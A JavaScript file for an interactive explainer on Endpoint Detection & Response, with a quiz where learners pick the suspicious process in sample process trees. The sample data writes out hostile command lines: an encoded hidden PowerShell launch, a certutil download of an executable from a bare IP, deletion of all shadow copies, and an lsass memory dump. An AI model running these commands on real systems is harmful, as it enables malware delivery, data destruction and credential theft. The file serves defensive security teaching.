/* =====================================================================
   explainers/edr.js: "EDR: a security camera with a brain"
   ===================================================================== */
(function () {
  const esc = EX.esc;
  /* Process trees: [depth, process, command line, bad?, explanation] */
  const TREES = [
    { host: 'LAPTOP-SAM', note: 'Sam opened an email attachment called Invoice_Dec.docm', nodes: [
      [0, 'explorer.exe', '', 0], [1, 'chrome.exe', '--profile-directory=Default', 0], [1, 'outlook.exe', '', 0],
      [2, 'winword.exe', '"C:\\Users\\sam\\Downloads\\Invoice_Dec.docm"', 0],
      [3, 'powershell.exe', '-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA…', 1, 'Word should never start PowerShell, let alone hidden with an encoded command. That\'s a malicious macro downloading malware.'],
      [1, 'teams.exe', '', 0],
    ] },
    { host: 'LAPTOP-PRIYA', note: 'Priya is working on a spreadsheet', nodes: [
      [0, 'services.exe', '', 0], [1, 'svchost.exe', '-k netsvcs -p', 0], [0, 'explorer.exe', '', 0],
      [1, 'excel.exe', '"Q4 forecast.xlsx"', 0],
      [2, 'cmd.exe', '/c certutil -urlcache -f http://203.0.113.7/a.exe %TEMP%\\a.exe', 1, 'Excel → cmd → certutil downloading an .exe from a bare IP address. Attackers abuse built-in Windows tools ("living off the land") to avoid detection.'],
      [1, 'spotify.exe', '', 0],
    ] },
    { host: 'SRV-FILES-02', note: 'A file server, late at night', nodes: [
      [0, 'services.exe', '', 0], [1, 'svchost.exe', '-k LocalService', 0], [1, 'backupagent.exe', '--nightly', 0],
      [0, 'explorer.exe', '', 0], [1, 'cmd.exe', '', 0],
      [2, 'vssadmin.exe', 'delete shadows /all /quiet', 1, 'Deleting all Volume Shadow Copies (Windows\' built-in restore points) is a classic step right before ransomware encrypts everything.'],
    ] },
    { host: 'LAPTOP-ALEX', note: 'Alex (IT) is "troubleshooting"', nodes: [
      [0, 'explorer.exe', '', 0], [1, 'notepad.exe', 'notes.txt', 0], [1, 'cmd.exe', '', 0],
      [2, 'procdump64.exe', '-accepteula -ma lsass.exe C:\\Temp\\lsass.dmp', 1, 'Dumping the memory of lsass.exe is how attackers steal passwords and hashes from Windows. Even if it\'s really Alex, it needs investigating.'],
      [2, 'ipconfig.exe', '/all', 0],
    ] },
  ];
  const RESPONSES = [
    ['🔌 Isolate the host', 'Cut the machine off the network (except from the EDR console) so the attacker can\'t spread or exfiltrate. Usually the first move.'],
    ['⛔ Kill the process tree', 'Stop the malicious process and everything it started.'],
    ['🗑️ Quarantine the file', 'Move the malicious file somewhere it can\'t run, and block its hash on every machine.'],
    ['🔍 Hunt across the fleet', 'Search every device for the same file, IP address or behaviour. Is it just this laptop?'],
  ];

  const html = `
${EX.hero('EDR: a security camera with a brain', 'Old antivirus was a bouncer with a list of wanted faces. <b>Endpoint Detection &amp; Response (EDR)</b> is a camera in every laptop and server that records <i>behaviour</i> (which program started what, and what it did), spots suspicious patterns, and lets defenders respond in seconds.', 5, 'Intermediate')}
${EX.tldr('EDR records what happens on every device and looks for <b>behaviour</b> that doesn\'t fit (like Word launching PowerShell) instead of only known-bad files. When it finds something, defenders can isolate the machine, kill the process and hunt for the same thing everywhere.')}
${EX.cast([
  ['📼', 'The recorder', 'A small agent on every device logs processes, files, network connections and logins.'],
  ['🧠', 'The brain', 'Rules and machine learning spot suspicious <i>chains</i> of behaviour.'],
  ['🚨', 'The response team', 'Analysts (yours, or a managed service) who investigate and act from the console.'],
])}

<h2>Spot the bad process</h2>
<p>These are <b>process trees</b>: who started whom. Each one hides one suspicious process. Click it.</p>
<div class="ex-sim ex-edr">
  <div class="ex-edr-head"></div>
  <div class="ex-tree"></div>
  <div class="ex-edr-out" aria-live="polite"></div>
</div>

<h2>Antivirus vs EDR</h2>
${EX.vs(
  { h: '🛂 Traditional antivirus', sub: 'Checks files against a list of known malware', items: ['Great at known malware', 'Misses new or custom malware', 'Blind to "living off the land" (abusing legit tools)', 'Little history to investigate with'] },
  { h: '📼 EDR', sub: 'Watches behaviour and keeps a recording', items: ['Spots suspicious behaviour, even from trusted tools', 'Full timeline: what happened before and after', 'Respond remotely: isolate, kill, quarantine', 'Hunt for the same threat across every device'] },
)}
${EX.cards([
  ['🧩 XDR', 'Extended detection &amp; response: EDR plus email, identity, cloud and network data, correlated in one place.'],
  ['🤝 MDR', 'Managed detection &amp; response: an outside team watches your EDR 24/7. Great for companies without their own SOC.'],
])}

${EX.cant('What EDR can\'t do', [
  ['Watch devices it isn\'t on.', 'Printers, old servers and personal phones without an agent are blind spots.'],
  ['Act on alerts nobody reads.', 'Detection only works if someone, or something, responds quickly.'],
  ['Survive being switched off.', 'Attackers try to disable EDR first. Tamper protection and alerts on "agent went silent" matter.'],
  ['Read intent.', 'An admin running admin tools looks a lot like an attacker running admin tools.'],
], 'EDR turns "we got hacked months ago and found out today" into "we caught it 4 minutes after the click".')}

${EX.gloss([
  ['Endpoint', 'Any device: laptop, desktop, server, sometimes phones.'],
  ['EDR', 'Endpoint detection &amp; response. Records behaviour, detects threats, enables response.'],
  ['Process tree', 'Which program started which. Odd parent–child pairs are big clues.'],
  ['Living off the land', 'Attackers using built-in tools (PowerShell, certutil, WMI) to blend in.'],
  ['IOC', 'Indicator of compromise: a known-bad hash, IP or domain.'],
  ['Threat hunting', 'Proactively searching for attackers who haven\'t triggered an alert yet.'],
  ['Host isolation', 'Cutting a device off the network remotely while keeping the EDR connection.'],
])}`;

  function init(root) {
    let round = 0, score = 0, answered = false;
    const head = root.querySelector('.ex-edr-head'), tree = root.querySelector('.ex-tree'), out = root.querySelector('.ex-edr-out');
    function show() {
      answered = false;
      if (round >= TREES.length) {
        tree.innerHTML = ''; head.innerHTML = '';
        out.innerHTML = `<div class="ex-final"><div class="ex-big">${score}/${TREES.length}</div><p>Rank: <b>${score === TREES.length ? '🕵️ Threat Hunter' : score >= 2 ? '👁️ Analyst' : '😴 Alert Snoozer'}</b></p>
          <button class="btn primary" data-again>Play again</button></div>`;
        return;
      }
      const T = TREES[round];
      head.innerHTML = `<span>Alert ${round + 1} of ${TREES.length} · <b>${T.host}</b></span><span class="ex-muted">${T.note}</span>`;
      tree.innerHTML = T.nodes.map(([d, p, args], i) => `<button type="button" class="ex-proc" data-i="${i}" style="--d:${d}">
        <span class="ex-proc-tw">${d ? '└─ ' : ''}</span><b>${esc(p)}</b> <span class="ex-proc-args">${esc(args)}</span></button>`).join('');
      out.innerHTML = '<p class="ex-muted">Click the process you\'d investigate.</p>';
    }
    tree.addEventListener('click', e => {
      const b = e.target.closest('.ex-proc'); if (!b || answered) return;
      answered = true;
      const T = TREES[round], node = T.nodes[+b.dataset.i], badIdx = T.nodes.findIndex(n => n[3]), bad = T.nodes[badIdx];
      const right = !!node[3]; if (right) score++;
      tree.querySelectorAll('.ex-proc')[badIdx].classList.add('bad');
      if (!right) b.classList.add('miss');
      out.innerHTML = `<div class="ex-g-res ${right ? 'ok' : 'bad'}"><b>${right ? '🎯 Caught it!' : 'Not that one.'}</b> <code>${esc(bad[1])}</code>: ${bad[4]}</div>
        <p class="ex-muted">Pick a response:</p><div class="ex-edr-resp">${RESPONSES.map(([n], i) => `<button type="button" class="btn" data-r="${i}">${n}</button>`).join('')}</div>
        <div class="ex-edr-r"></div>
        <button class="btn primary" data-next>${round + 1 < TREES.length ? 'Next alert →' : 'See my score'}</button>`;
    });
    out.addEventListener('click', e => {
      const r = e.target.closest('[data-r]');
      if (r) { out.querySelector('.ex-edr-r').innerHTML = `<p class="ex-sim-story"><b>${RESPONSES[+r.dataset.r][0]}:</b> ${RESPONSES[+r.dataset.r][1]}</p>`; return; }
      if (e.target.closest('[data-next]')) { round++; show(); }
      if (e.target.closest('[data-again]')) { round = 0; score = 0; show(); }
    });
    show();
  }

  EXPLAINERS.edr = { html, init };
})();
